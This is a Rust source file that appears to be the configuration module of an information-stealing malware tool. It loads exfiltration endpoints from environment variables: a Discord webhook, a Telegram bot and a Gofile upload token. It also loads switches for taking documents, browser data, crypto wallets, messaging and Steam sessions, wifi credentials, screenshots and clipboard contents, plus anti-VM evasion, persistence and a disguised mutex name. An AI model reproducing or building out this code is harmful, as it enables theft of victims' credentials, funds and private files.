//! Runtime configuration from the environment (same variable names as v2).

pub struct Config {
    pub discord_webhook: String,
    pub telegram_token: String,
    pub telegram_chat: String,
    pub gofile_token: String,
    pub gofile_folder: String,
    pub docs: bool,
    pub browsers: bool,
    pub wallets: bool,
    pub discord: bool,
    pub telegram: bool,
    pub steam: bool,
    pub wifi: bool,
    pub screenshot: bool,
    pub clipboard: bool,
    pub anti_vm: bool,
    pub persist: bool,
    pub cleanup: bool,
    pub max_doc_bytes: u64,
    pub max_doc_files: usize,
    pub wallet_max_bytes: u64,
    pub part_mb: usize,
    pub mutex: String,
}

fn env(name: &str, default: &str) -> String {
    std::env::var(name).unwrap_or_else(|_| default.to_string())
}

fn flag(name: &str) -> bool {
    env(name, "1") == "1"
}

fn bool_env(name: &str, default: bool) -> bool {
    env(name, if default { "1" } else { "0" }) == "1"
}

impl Config {
    pub fn from_env() -> Self {
        Self {
            discord_webhook: env("ST_DISCORD_WEBHOOK", ""),
            telegram_token: env("ST_TELEGRAM_TOKEN", ""),
            telegram_chat: env("ST_TELEGRAM_CHAT", ""),
            gofile_token: env("ST_GOFILE_TOKEN", ""),
            gofile_folder: env("ST_GOFILE_FOLDER", ""),
            docs: flag("ST_DOCS"),
            browsers: flag("ST_BROWSERS"),
            wallets: flag("ST_WALLETS"),
            discord: flag("ST_DISCORD"),
            telegram: flag("ST_TELEGRAM"),
            steam: flag("ST_STEAM"),
            wifi: flag("ST_WIFI"),
            screenshot: flag("ST_SCREENSHOT"),
            clipboard: flag("ST_CLIPBOARD"),
            anti_vm: bool_env("ST_ANTI_VM", false),
            persist: bool_env("ST_PERSIST", false),
            cleanup: flag("ST_CLEANUP"),
            max_doc_bytes: env("ST_DOC_MAX", &(5u64 * 1024 * 1024).to_string()).parse().unwrap_or(5 * 1024 * 1024),
            max_doc_files: env("ST_DOC_MAX_FILES", "300").parse().unwrap_or(300),
            wallet_max_bytes: env("ST_WALLET_MAX", &(2u64 * 1024 * 1024).to_string()).parse().unwrap_or(2 * 1024 * 1024),
            part_mb: env("ST_PART_MB", "9").parse().unwrap_or(9),
            mutex: env("ST_MUTEX", "Global\\svcnotify_1c4f"),
        }
    }

    pub fn has_channel(&self) -> bool {
        !self.discord_webhook.is_empty() || !self.telegram_token.is_empty() || !self.gofile_token.is_empty()
    }
}
